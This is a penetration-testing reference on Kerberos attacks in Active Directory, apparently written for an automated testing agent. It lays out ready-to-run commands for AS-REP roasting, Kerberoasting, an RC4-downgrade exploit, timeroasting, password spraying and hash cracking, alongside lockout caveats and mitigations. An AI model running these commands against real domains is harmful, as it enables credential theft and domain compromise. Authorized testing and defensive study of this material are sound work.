
# AD Kerberos — Kerberos Attack Techniques

Scope/ROE and severity caveats: see `ad-methodology`. Techniques here *obtain
or abuse* legitimate Kerberos material (crackable hashes, delegated/impersonated
tickets, relayed auth) rather than forging from scratch for persistence — that's
`references/persistence-tickets.md`. File-specific: roasting and pre-auth brute force
(not AS-REP enumeration, which is read-only LDAP) can trip account lockout —
confirm the threshold and get sign-off before mass-targeting a user list/wordlist.

Exec/job paths for alias-only tools and the operator-provisioned tag: `references/tooling.md` § Exec-safe tool invocations. Capture/relay listeners: `references/relay-lateral-movement.md`
§ Listener Ports.

## Scope

- **Roasting** — AS-REP roasting + RC4-downgrade (CVE-2022-33679) + MitM AS-REP catching; Kerberoasting (+ without-pre-auth, + targeted); timeroasting (+ authenticated).
- **Pre-auth** — Kerberos pre-auth brute-forcing + user enumeration.
- **Delegation** — unconstrained, constrained (with/without protocol transition), resource-based constrained (RBCD, incl. SPN-less accounts); S4U2self/S4U2proxy extensions + S4U2self local-privilege-escalation.
- **Protocol bugs** — bronze bit forwardable-flag bypass (CVE-2020-17049), UnPAC-the-hash via PKINIT+U2U, PAC-validation-bypass class (forged-PAC from MS14-068, sAMAccountName spoofing/missing-PAC DC impersonation from NoPac, dollar-ticket name confusion).
- **Relay / coercion** — HTTP/multicast poisoning, DNS via mitm6, SMB, reflective relay. (Ticket forging for persistence → `references/persistence-tickets.md`.)
- **Use** — a held ticket or ccache presented to a website (HTTP Negotiate/SPNEGO).

## Kerberos Ticket Mechanics

- **TGT** via `AS-REQ`/`AS-REP`, gated by pre-authentication (the client encrypts a timestamp
  with its long-term key: DES/RC4 = NT hash, AES128, AES256).
- **ST** via `TGS-REQ`/`TGS-REP` with a valid TGT; encrypted with the *target service
  account's* key.
- Both carry a **PAC** (group memberships, SIDs), KDC-signed, that the target service should
  validate.
- **S4U2self**: a service gets an ST *to itself* for another user, without that user's
  credentials. **S4U2proxy**: uses that forwardable ST to get an ST to a different service for
  the same user — the mechanism behind constrained delegation and RBCD.
- An ST is requested by SPN, by a `$`-suffixed `sAMAccountName`, or (U2U) by any UPN.

## Clock skew (`KRB_AP_ERR_SKEW`)

The KDC answers `KRB_AP_ERR_SKEW` when the request's timestamp differs from
the DC's clock by more than five minutes — read it as a clock problem, not a
credential problem. Measure the DC's time without touching it (the SMB
negotiate time, or the `Date` header of an HTTP answer from the DC), then
wrap each Kerberos client in `faketime` with the measured offset instead of
changing the pod's clock:

```bash
nmap -Pn -p 445 --script smb2-time <DC_IP>                        # SMB negotiate time
curl -sI http://<DC_IP>/ | grep -i '^date:'                       # Date header of an HTTP answer
faketime '<MEASURED_DC_TIME>' GetUserSPNs.py -dc-host <DC_FQDN> -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASS>' -request
```

Check `command -v faketime` first; where the pod lacks it, hand back the
prerequisite rather than setting the pod's clock. Use FQDNs with Kerberos, so
the DC a client talks to is the one whose clock was measured.

## A Kerberos ticket to a website (`WWW-Authenticate: Negotiate`, ccache, curl)

**Assumption:** a site behind Windows sign-on needs the user's password. A ticket is enough: a TGT in a ccache, or a
service ticket for the site's `HTTP/<fqdn>` alone, without the KDC in reach.

**Signal:** a `401` with `WWW-Authenticate: Negotiate`, and a `krb5cc_*` file, a `.ccache` or a keytab from a foothold.
**Where:** IIS with Windows authentication, Apache `mod_auth_gssapi`, Java and Hadoop web interfaces, internal admin
panels. A ticket recovered during the engagement is a credential: record it, and its use takes the `cred-use` gate.

```bash
export KRB5CCNAME=FILE:/workspace/evidence/<user>.ccache
klist -e                                                   # principal, realm, expiry, encryption types
curl -sS -o /dev/null -w '%{http_code}\n' http://<FQDN>/   # control, in a curl of its own: 401
curl -sS -i --negotiate -u : http://<FQDN>/                # `-u :` hands over no name: the ticket has it
klist                                                      # a line HTTP/<FQDN>@<REALM> is new: the KDC gave the ticket
```

Write the host as its SPN has it: curl asks for `HTTP/<host of the URL>`, so an address or an alias asks for a name the
KDC does not know. Where the name does not resolve in the pod, add `--resolve <FQDN>:80:<IP>`. The pod needs the realm's
KDC in a `krb5.conf` (`KRB5_CONFIG` names one of yours) unless the ccache already holds the service ticket.

**Proof:** `200` with a page that names the principal, where the control got `401`. A `403` after the exchange, or a
`401` whose `WWW-Authenticate: Negotiate` carries a token, may be a login without a right to this page: try another page,
and take none of them for a login until one names the principal.

**Not it:** the `401` again. `curl -v` says why:

| `curl -v` says | Meaning |
|---|---|
| `No Kerberos credentials available` | `KRB5CCNAME` names no readable cache |
| `Ticket expired` | the cache is read, its ticket is too old |
| `Server HTTP/… not found in Kerberos database` | wrong name for the SPN |
| `Cannot find KDC for realm`, `Cannot contact any KDC` | no KDC known, or none in reach |
| a clock skew error | § Clock skew, above |
| no GSS line, and the site offers `NTLM` alone | no Kerberos there |

Several URLs in one curl share connections. A server that ties the login to the connection may answer a later request
without credentials as the ticket's user, so each control runs in its own curl.

**Siblings:** a keytab gives the ticket (`references/recon-objects.md`, keytab files); a delegation right gives one for
`HTTP/<FQDN>` as another user (`references/kerberos-delegation.md`). Signed in → `skill_ref('web-authz', 'access-control')`
for what this user reaches.

## Roasting Techniques

### AS-REP Roasting

Accounts with `DONT_REQ_PREAUTH` set (`userAccountControl` bit
`0x400000`) skip pre-auth entirely — anyone can request a TGT for them
without credentials, and the returned `AS-REP` is encrypted with the
target's key, crackable offline.

Find them:
```bash
bloodyAD -u user -p 'Passw0rd' -d domain.local --host $DC get search \
  --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' \
  --attr sAMAccountName

# PowerView (Windows only)
Get-DomainUser -PreauthNotRequired -Properties distinguishedname -Verbose
```

Roast:
```bash
# Impacket — dynamic LDAP-derived user list or a supplied file, no creds needed at all
GetNPUsers.py -request -format hashcat -outputfile asrep.txt -dc-ip $DC_IP "$DOMAIN/"
GetNPUsers.py -usersfile users.txt -request -format hashcat -outputfile asrep.txt -dc-ip $DC_IP "$DOMAIN/"

# Rubeus (Windows, from a domain session)
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# netexec
netexec ldap $DC_IP -u user -p pass --kdcHost $DC_IP --asreproast asrep.txt
```
Crack with `hashcat -m 18200` or `/opt/tools/john/run/john --format=krb5asrep`.

**RC4 downgrade (CVE-2022-33679)** — against the same
`DONT_REQ_PREAUTH` accounts, an unauthenticated encryption-downgrade
attack forces RC4-MD4 and recovers the session key via a known-plaintext
attack against the AS-REP, without needing an offline crack at all
([CVE-2022-33679.py](https://github.com/Bdenneu/CVE-2022-33679)):
```bash
python CVE-2022-33679.py DOMAIN.LOCAL/User DC01.DOMAIN.LOCAL   # not in the image: operator-provisioned
export KRB5CCNAME=User.ccache
netexec smb DC01.DOMAIN.LOCAL -k --shares
```

*Applicability*: this needs a DC that still permits RC4 for the account and is
not patched for the 2022 fix; on current DCs expect failure and read it as
environment (`msDS-SupportedEncryptionTypes`, DC patch level), not tool failure.

**AS-REP roasting without a misconfiguration** — with a MitM position
(ARP/LLMNR/DHCPv6 poisoning), [ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher)
proxies real AS-REP exchanges and can force an RC4 downgrade on the fly,
harvesting crackable material even when no account actually has
`DONT_REQ_PREAUTH` set:
```bash
ASRepCatcher relay -dc $DC_IP          # operator-run: ARP-spoofs + forces RC4 if supported
ASRepCatcher listen                    # operator-run: passive, no packet alteration
```
Both modes ARP-poison (listen mode the gateway's cache only), and `relay` also flushes the pod's
iptables rules and binds 88/tcp: operator setup, never run from the pod — hand back
(`references/relay-lateral-movement.md` § Listener Ports).

Forcing RC4 only works where the account/DC still allows it: AES-only
`msDS-SupportedEncryptionTypes`, or a DC on the 2026 AES-default update
(KB5073381), yields nothing — record that as
environment.

*Mitigation*: pre-authentication should be enabled for all accounts
(default); if disabled for legacy application compatibility, pair it with
a very long/random password.

### Kerberoasting

Any authenticated user can request an ST for any SPN; the ST is encrypted with the service
account's key, so a human-chosen password is crackable offline.

```bash
# Impacket
GetUserSPNs.py -outputfile roast.txt -dc-ip $DC_IP "$DOMAIN/$USER:$PASSWORD"
GetUserSPNs.py -outputfile roast.txt -hashes ":$NT_HASH" -dc-ip $DC_IP "$DOMAIN/$USER"

# netexec
netexec ldap $DC_IP -u user -p pass --kerberoasting roast.txt --kdcHost $DC_IP

# Rubeus
Rubeus.exe kerberoast /stats                       # see which accounts are RC4 vs AES, and password age
Rubeus.exe kerberoast /outfile:roast.txt            # RC4 ticket if account supports it
Rubeus.exe kerberoast /tgtdeleg                     # forces RC4 request even for AES-enabled accounts
Rubeus.exe kerberoast /rc4opsec                     # only enumerates/roasts accounts lacking AES support
```
Hashcat modes: `13100` (RC4/etype23), `19600` (AES128/etype17), `19700`
(AES256/etype18). `hashcat -m 13100 roast.txt wordlist.txt`. A ticket for a computer's own account (its name ends
in `$`) is worth one guess, that name in lower case without the `$`: leave it out of a word list's run.

The hashcat mode is decided by the account and DC, not the tool: explicit AES-only
`msDS-SupportedEncryptionTypes`, or no explicit value on a DC that now assumes AES-SHA1
(default change from 2026-04-14, KB5073381), returns etype 17/18 tickets, far slower to crack.
Run `/stats` first; no etype 23 tickets is not a tool failure and not proof the account is
strong.

A ticket can be requested by SAN alone (no SPN) if the `sAMAccountName` ends in `$`.

**Kerberoasting without pre-authentication** — an `AS-REQ` crafted to return an ST instead of
a TGT; combined with a `DONT_REQ_PREAUTH` account for the initial request, this roasts a
target service with no AD account at all:
```bash
GetUserSPNs.py -no-preauth "NO_PREAUTH_USER" -usersfile services.txt -dc-host $DC_HOST "$DOMAIN/"
Rubeus.exe kerberoast /outfile:roast.txt /domain:"$DOMAIN" /dc:$DC_HOST /nopreauth:"NO_PREAUTH_USER" /spn:"$TARGET_SPN"
```

**Targeted Kerberoasting** — if you control (or compromise) an account
with `GenericAll`/`GenericWrite` on another principal (or membership in
`Account Operators`), abuse write access to `servicePrincipalName` to
temporarily set an SPN, roast, then remove it —
[targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast)
automates the whole set/roast/unset cycle
(`/opt/tools/targetedKerberoast/venv/bin/python3 /opt/tools/targetedKerberoast/targetedKerberoast.py
-d "$DOMAIN" -u "$USER" -p "$PASSWORD" --dc-ip $DC_IP -o roast.txt`; the temporary SPN is a
`state-change`).

*Mitigation*: long (>32 char) random passwords on any SPN-bearing
account; audit for accounts that shouldn't have an SPN at all.

### Timeroasting

Abuses Microsoft's proprietary NTP authentication extension: a client's
NTP request includes its computer/trust account RID, and the DC responds
with a MAC computed over the account's NTLM hash — **no authentication
required to make the request**. Unlike Kerberoasting, returns RIDs rather
than account names, and no logon is involved. The requester needs only UDP/123 to a DC; trust
accounts answer as computers do.

```bash
# Unauthenticated (no creds needed)
netexec smb $DC_IP -M timeroast

# Authenticated — resolves RID -> hostname automatically, ~10x faster to crack
Invoke-AuthenticatedTimeRoast -DomainController $DC_IP -GenerateWordlist
```
**Two authenticator forms.** Legacy MS-SNTP answers are 68 bytes (MD5); the extended form is 120
bytes (HMAC-SHA512 over a derived key), and current Windows time clients send it by default. A
capture or a tool that shows 120-byte packets and yields no cracks is this, not a strong password:
mode 31300 reads the legacy form only, and no hashcat mode read the extended one as of November
2026 (tooling for it is published outside hashcat). Defenders
who watch it look for one host asking for the signature of any account other than its own, so one
RID is enough to alert: on a red team, fewer RIDs lower the volume, not that signal.

Crack the legacy form with `hashcat -m 31300 -a 0 -O hashes.txt wordlist.txt --username`
(hashcat ≥ 7.0.0 required; the image's is 6.2.6: hand the capture back) or the bundled `timecrack.py`
(not in the image: operator-provisioned). Supplement the
wordlist with lowercased, `$`-stripped computer names — accounts created
via `net computer` or the legacy pre-Windows-2000 compatibility option
often have their password match the hostname.

## Kerberos Pre-Auth Bruteforcing & User Enumeration

Kerberos pre-auth (`AS-REQ`) is a faster, stealthier guessing channel than NTLM and an
unauthenticated username-validity oracle: invalid username → `KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN`,
valid → TGT or `KRB5KDC_ERR_PREAUTH_REQUIRED`.

```bash
# username enumeration only
nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='DOMAIN',userdb=users.txt $DC_IP

# credential bruteforce/spray
kerbrute bruteuser -d $DOMAIN passwords.txt user
smartbrute brute -bU users.txt -bP passwords.txt kerberos -d $DOMAIN
smartbrute smart -bP passwords.txt ntlm -d $DOMAIN -u $USER -p $PASSWORD kerberos   # LDAP-enumerates targets first, avoids blind spraying
```
UDP is fastest but can trip `KRB_ERR_RESPONSE_TOO_BIG` for users in many groups. Highest
lockout-risk technique in this file — throttle explicitly and confirm the lockout policy first
(see `web-auth`'s lockout-testing approach for finding that threshold safely).
